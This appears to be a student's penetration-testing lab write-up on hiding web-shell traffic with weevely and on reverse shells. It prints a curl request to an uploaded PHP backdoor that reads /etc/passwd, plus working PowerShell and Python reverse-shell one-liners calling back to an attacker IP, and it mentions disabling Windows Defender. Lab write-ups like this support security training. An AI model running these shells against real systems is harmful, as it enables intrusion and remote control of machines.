## Introduction

For this week there were two labs one used the program `weevely` which is installed on kali linux by default to allow an encrypted shell to be placed on the target so it is harder for the target to detect what the pentester is doing. The other part of this week's lab was working with different types of reverse shells. 

## Labs


## Using the webshell
Before when a shell was deployed on a system all the commands a user ran can be easily viewed in plaintext. If a system has any type of IDS on it the activity will immediately be marked as suspicious and will stop everything the penester is trying to do. Below the `simple-backdoor.php` script was ran and printed out the contents of `/etc/passwd`
```
curl -X GET "http://10.0.5.25/upload/emily-reverse-2.php?cmd=cat+/etc/passwd"
```
![cat-etc-passwd](https://user-images.githubusercontent.com/61421800/139466688-8f2067a5-84ce-403c-a218-ced441d2dcc2.PNG)

As shown it will show the contents of /etc/passwd although in a wireshark capture the command itself and the contents of the `/etc/passwd` are seen with wireshark.

![1](https://user-images.githubusercontent.com/61421800/139467258-f31bd4ab-27d5-4d3c-9cf3-63ec4ade7b25.PNG)

![wireshark](https://user-images.githubusercontent.com/61421800/139467453-63cca5e7-03f6-4941-b075-1fda08249be0.PNG)

This is not ideal so weekly can be used to obfuscate the commands used. First an agent for weevely is generated in the following command 
```
```

![generate-weevely-agent](https://user-images.githubusercontent.com/61421800/139453447-e01d37d1-0b6a-4b14-a769-8db09b754c9c.PNG)

![agent-contents](https://user-images.githubusercontent.com/61421800/139453444-0d534961-1014-4608-8335-babc71014cc3.PNG)

![place-weevely-file](https://user-images.githubusercontent.com/61421800/139453443-985ac3ff-679d-4cd9-bc01-95c31b03d27e.PNG)

![2](https://user-images.githubusercontent.com/61421800/139453697-e9f81ecd-4845-4b03-a19d-ea6e38f7a942.PNG)


![3](https://user-images.githubusercontent.com/61421800/139454057-b96ae1dc-51a4-4f4e-b57e-6b68b77b31c9.PNG)

## lab 8.2

![1](https://user-images.githubusercontent.com/61421800/139457630-e329d77b-056c-4bd7-9d15-b5aaf1573488.PNG)
![1 1](https://user-images.githubusercontent.com/61421800/139457614-86325a57-e676-4779-ba12-30b8bf8da4c7.PNG)
![2](https://user-images.githubusercontent.com/61421800/139461510-6cbec363-dfcb-4cd7-bf79-c0025f4791df.PNG)

on windows
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.159',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

![windows-script-fail](https://user-images.githubusercontent.com/61421800/139462916-1f781b82-e2bc-45a1-b5ab-b284fa9cea4d.PNG)

![turn-off-defender](https://user-images.githubusercontent.com/61421800/139463251-60428ea8-0aa5-4fe0-9404-dbf92a9e5e55.PNG)

Now when re-running the script it will function and allow the kali machine to connect to the windows machine and run commands.

![3](https://user-images.githubusercontent.com/61421800/139463499-724a4bb9-21bd-445f-afa6-731ebfbbe8e7.PNG)

script taken from here: [https://highon.coffee/blog/reverse-shell-cheat-sheet/]() 
The python script was as follows 
```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.159",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
![4](https://user-images.githubusercontent.com/61421800/139465194-827bf9e6-a666-46cc-89ce-523d50a7d2ae.PNG)

